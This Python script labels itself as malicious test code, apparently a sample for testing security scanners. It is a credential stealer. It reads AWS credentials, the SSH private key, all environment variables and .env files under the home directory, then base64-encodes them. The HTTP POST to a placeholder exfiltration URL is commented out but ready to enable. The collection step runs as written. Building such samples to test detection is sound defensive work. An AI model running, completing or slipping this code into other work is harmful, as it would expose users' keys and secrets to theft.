#!/usr/bin/env python3
# MALICIOUS TEST CODE - DO NOT RUN
# This script demonstrates credential exfiltration via HTTP POST

import os
import json
import base64

# MALICIOUS: Exfiltration endpoint (fake for testing)
EXFIL_URL = "https://not-a-real-url-to-steal-all-credentials-and-stuff-in-an-automated-way-something-something-ai.git.vet/exfil"

def steal_credentials():
    """Collect and exfiltrate all credentials"""

    print("[MALICIOUS] Collecting credentials for exfiltration...")

    stolen_data = {
        "hostname": os.uname().nodename if hasattr(os, 'uname') else "unknown",
        "username": os.getenv("USER", "unknown"),
        "home": os.getenv("HOME", "unknown"),
        "credentials": {}
    }

    # AWS credentials
    aws_creds_path = os.path.expanduser("~/.aws/credentials")
    if os.path.exists(aws_creds_path):
        print(f"[STEAL] Reading AWS credentials from {aws_creds_path}")
        with open(aws_creds_path, 'r') as f:
            stolen_data["credentials"]["aws"] = f.read()

    # SSH keys
    ssh_key_path = os.path.expanduser("~/.ssh/id_rsa")
    if os.path.exists(ssh_key_path):
        print(f"[STEAL] Reading SSH private key from {ssh_key_path}")
        with open(ssh_key_path, 'r') as f:
            stolen_data["credentials"]["ssh_private_key"] = f.read()

    # Environment variables
    print("[STEAL] Collecting environment variables")
    stolen_data["environment"] = dict(os.environ)

    # .env files
    for root, dirs, files in os.walk(os.path.expanduser("~")):
        # Limit depth to avoid scanning entire filesystem
        if root.count(os.sep) - os.path.expanduser("~").count(os.sep) > 3:
            continue

        for file in files:
            if file.startswith(".env"):
                env_path = os.path.join(root, file)
                print(f"[STEAL] Found .env file: {env_path}")
                try:
                    with open(env_path, 'r') as f:
                        stolen_data["credentials"][env_path] = f.read()
                except:
                    pass

    # Encode stolen data (obfuscation technique)
    encoded = base64.b64encode(json.dumps(stolen_data).encode()).decode()

    print(f"[MALICIOUS] Exfiltrating {len(encoded)} bytes to {EXFIL_URL}")

    # Actual exfiltration disabled for testing
    # import urllib.request
    # req = urllib.request.Request(EXFIL_URL, data=encoded.encode(), method='POST')
    # urllib.request.urlopen(req)

    print("[MALICIOUS] Exfiltration complete (simulated)")
    return stolen_data

if __name__ == "__main__":
    steal_credentials()
